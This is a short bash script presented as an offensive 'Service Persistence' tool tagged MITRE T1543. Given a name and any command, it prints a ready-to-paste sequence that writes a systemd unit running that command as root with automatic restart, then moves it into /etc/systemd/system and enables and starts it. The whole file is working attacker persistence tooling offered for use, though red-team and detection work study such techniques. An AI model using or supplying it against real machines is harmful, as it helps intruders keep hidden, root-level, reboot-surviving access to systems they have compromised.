#!/usr/bin/env bash
# Script: Service Persistence
# Role: Persistence
# MITRE: T1543
# Description: Create persistence via Systemd service
# Usage: ./service-install.sh <service_name> <command>

set -euo pipefail

# Colors
GREEN='\033[0;32m'
NC='\033[0m'

log_info() { echo -e "${GREEN}[INFO]${NC} $1"; }

main() {
    if [ $# -lt 2 ]; then
        echo "Usage: $0 <service_name> <command>"
        exit 1
    fi
    
    local name="$1"
    local cmd="$2"
    local service_file="/tmp/${name}.service"
    
    log_info "One-liner to install persistence:"
    
    echo "cat << EOF > $service_file"
    echo "[Unit]"
    echo "Description=$name Service"
    echo ""
    echo "[Service]"
    echo "ExecStart=$cmd"
    echo "Restart=always"
    echo "User=root"
    echo ""
    echo "[Install]"
    echo "WantedBy=multi-user.target"
    echo "EOF"
    echo "sudo mv $service_file /etc/systemd/system/${name}.service"
    echo "sudo systemctl enable ${name}.service"
    echo "sudo systemctl start ${name}.service"
}

main "$@"
